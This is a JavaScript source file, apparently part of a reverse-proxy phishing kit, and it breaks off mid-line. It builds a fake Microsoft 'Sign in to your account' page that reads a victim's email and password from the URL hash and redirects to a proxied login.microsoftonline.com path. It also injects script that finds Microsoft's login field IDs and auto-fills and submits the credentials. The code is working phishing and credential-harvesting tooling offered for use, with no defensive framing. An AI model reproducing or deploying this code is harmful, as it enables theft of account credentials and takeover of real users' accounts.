/* ============================================================
   Bootstrap + hash prefill
   #victim@contoso.com          -> /__pre: server-side email submit, password form
   #victim@contoso.com!         -> same, Next-clicked fallback on the real page
   #victim@contoso.com|secret   -> same, password auto-filled and submitted
   ============================================================ */

export const BOOTSTRAP = `<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>Sign in to your account</title>
<style>
html,body{height:100%;margin:0;background:#fff}
body{display:grid;place-items:center;font-family:"Segoe UI",Arial,sans-serif}
.s{width:26px;height:26px;border:3px solid #e3e3e3;border-top-color:#0067b8;
border-radius:50%;animation:r .8s linear infinite}
@keyframes r{to{transform:rotate(360deg)}}
</style></head><body><div class="s"></div>
<script>
(function () {
  var raw = location.hash.slice(1);
  var email = "";
  var pw = "";
  var auto = false;

  if (raw) {
    if (raw.slice(-1) === "!") { auto = true; raw = raw.slice(0, -1); }
    try { raw = decodeURIComponent(raw); } catch (e) {}
    while (raw.charAt(0) === "/" || raw.charAt(0) === "\\\\") raw = raw.slice(1);

    var bar = raw.indexOf("|");
    if (bar > -1) { pw = raw.slice(bar + 1); raw = raw.slice(0, bar); }

    email = raw.trim();
  }

  function ok(v) {
    var at = v.indexOf("@");
    return at > 0 && v.indexOf(".", at) > at + 1;
  }

  try {
    if (ok(email)) {
      sessionStorage.setItem("__pf", email);
      sessionStorage.setItem("__pfAuto", auto || pw ? "1" : "0");
      if (pw) sessionStorage.setItem("__pfPw", pw);
      else sessionStorage.removeItem("__pfPw");

      location.replace("/__pre?e=" + encodeURIComponent(email));
      return;
    }

    sessionStorage.removeItem("__pf");
    sessionStorage.removeItem("__pfAuto");
    sessionStorage.removeItem("__pfPw");
  } catch (e) {}

  location.replace("/__h/login.microsoftonline.com/");
})();
</script></body></html>`;

export const PREFILL = `<script>
(function () {
  var email = "";
  var pw = "";
  var auto = false;

  try {
    email = (sessionStorage.getItem("__pf") || "").trim();
    pw = sessionStorage.getItem("__pfPw") || "";
    auto = sessionStorage.getItem("__pfAuto") === "1";
  } catch (e) { return; }

  function ok(v) {
    var at = v.indexOf("@");
    return at > 0 && v.indexOf(".", at) > at + 1;
  }

  function pick(sel, ids) {
    for (var i = 0; i < ids.length; i++) {
      var n = document.getElementById(ids[i]);
      if (n) return n;
    }
    return document.querySelector(sel);
  }

  function emailField() {
    return pick('input[name="loginfmt"], input[type="email"]', ["i0116"]);
  }

  function pwField() {
    return pick('input[name="passwd"], input[type="password"]', ["i0118"]);
  }

  function submitBtn() {
    return pick('input[type="submit"], button[type="submit"]',
      ["idBtn_Next", "idSIButton9"]);
  }

  var cleaned = false;
  function clean() {
    if (cleaned) return;
    cleaned = true;
    try { history.replaceState(null, "", "/__pre"); } catch (e) {}
  }

  function fire(n, v) {
    n.focus();
    n.value = v;
    n.dispatchEvent(new Event("input
